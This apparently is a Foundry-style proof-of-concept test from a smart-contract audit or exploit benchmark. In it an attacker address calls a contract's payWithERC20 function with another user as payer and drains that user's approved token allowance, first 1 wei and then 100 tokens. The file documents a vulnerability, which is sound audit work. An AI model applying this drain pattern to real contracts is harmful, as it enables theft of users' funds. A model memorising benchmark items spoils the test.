// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_442_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        uint256 beforeBal = mockToken.balanceOf(attacker);

        // Dust boundary: 1 wei
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1, victim, attacker);
        assertEq(mockToken.balanceOf(attacker) - beforeBal, 1, "dust transfer failed");

        // Realistic amount
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);
        assertEq(mockToken.balanceOf(attacker) - beforeBal, 100e18 + 1, "realistic transfer failed");
    }
}
